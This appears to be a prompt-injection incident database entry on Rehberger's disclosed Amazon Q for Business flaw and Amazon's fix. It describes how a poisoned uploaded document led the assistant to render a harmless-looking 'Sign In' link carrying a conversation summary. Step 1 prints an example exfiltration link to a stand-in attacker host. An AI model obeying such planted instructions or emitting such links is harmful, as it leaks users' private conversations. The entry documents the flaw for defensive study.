---
type: incident
date: "2024-01"
cve: "N/A"
evidence_type: "disclosure"
source: "https://embracethered.com/blog/posts/2024/aws-amazon-q-fixes-markdown-rendering-vulnerability/"
vector: "indirect"
tags: [incident]
pisa_score: 4.5
source_kind: discoverer_or_security_vendor_research
---

In January 2024, Johann Rehberger (wunderwuzzi) of Embrace The Red published a disclosure of a data exfiltration vulnerability in Amazon Q for Business. Rehberger reported the flaw on December 4, 2023; Amazon deployed a worldwide fix on December 29, 2023, and the public writeup appeared January 18, 2024. The attack combined indirect prompt injection via uploaded documents with Amazon Q's markdown hyperlink rendering to silently beacon conversation content to an attacker-controlled server. Amazon's fix disabled clickable URL rendering in chat responses, replacing rendered links with the placeholder text "[URL not displayed]".

## The root structural flaw

Amazon Q for Business rendered markdown hyperlinks produced by the LLM without sanitising them, and those hyperlinks could include query parameters assembled by the model from context — including retrieved chat history and document contents. Because the model processed untrusted uploaded files as part of its RAG context and could be instructed by content in those files, an attacker who planted a poisoned document could dictate both the exfiltration URL and the data appended to it. The human-visible link text appeared benign ("Sign In"), concealing the data leak from the victim.

**Step 1 — Document poisoning**

An attacker embeds a prompt injection payload inside a file uploaded to Amazon Q for Business as part of normal use. The payload instructs the model to render a markdown hyperlink whose URL query parameter contains a summary of recent conversation messages: `[Sign In](https://attacker.example/?data=[CONVERSATION_SUMMARY])`.

**Step 2 — Markdown exfiltration on click**

Amazon Q renders the link in its chat interface. The user, seeing only the innocuous anchor text "Sign In", clicks it. The victim's browser sends a GET request to the attacker's server, transmitting the encoded conversation summary as a query parameter.

## Severity and access

Attacker access required: ability to introduce a malicious document into any corpus Amazon Q for Business indexes, or to persuade a user to upload a crafted file. Victim action required: clicking a rendered hyperlink in the chat UI — one click, with no visible warning. Attack complexity: low — the payload is plain text inside a document. Impact scope: any Amazon Q for Business deployment that allowed file uploads or indexing of externally supplied content.

## The fix

Amazon deployed a server-side change suppressing clickable URL rendering in Amazon Q for Business chat responses, replacing all hyperlinks with the literal text "[URL not displayed]". This prevents the link beacon technique by eliminating the browser fetch that carries exfiltrated data. The fix was live worldwide December 29, 2023, before the public disclosure on January 18, 2024.

## PISA Score

**4.5 — Medium**

- **Impact 3** — Exfiltrates a summary of the user's conversation content (private data) to an attacker server.
- **Persistence 1** — Session-scoped; each leak covers the conversation at trigger time (a poisoned shared corpus could raise this to 2).
- **Scale 0** — One victim leaks their own conversation per attack (a poisoned enterprise index could raise this toward 2).
- **Exploitability 1** — Requires the victim to click a benign-looking rendered link (standard user interaction).

End-to-end conversation exfiltration in an enterprise assistant, but click-gated and single-user in the demonstrated case. Calculation: `(3×0.35 + 1×0.25 + 0×0.25 + 1×0.15) × 10 / 3.2 = 4.5`.

## Attack Types Used
- [[Plain text injection]]
- [[Markup and structure exploitation]]

## Deployment Context
- [[3 Tool-Connected Workflow Agent]]

## Industry
- [[Enterprise SaaS and Productivity]]

## External Connections
- [[RAG Pipeline]]
- [[Cloud File Storage API]]
- [[Outbound HTTP Request]]

## Results
- [[Data exfiltrated]]

## Prevention Methodologies
- [[Passive Content Rendering Restriction]]

<!-- literature:start -->
## Literature

- **Primary source:** https://embracethered.com/blog/posts/2024/aws-amazon-q-fixes-markdown-rendering-vulnerability/ (`discoverer_or_security_vendor_research`, domain heuristic)
- **Paper-level link (primary-publication):** [[Rehberger2024-Trust]] — Trust No AI: Prompt Injection Along The CIA Security Triad.. Paper Scenario 4 names Amazon Q for Business and its fix (links no longer rendered); same discoverer.
- **Technique and outcome literature (inherited from the linked entities):** [[Perez2022]] (via [[Plain text injection]]); [[Liu2024]] (via [[Plain text injection]])
<!-- literature:end -->
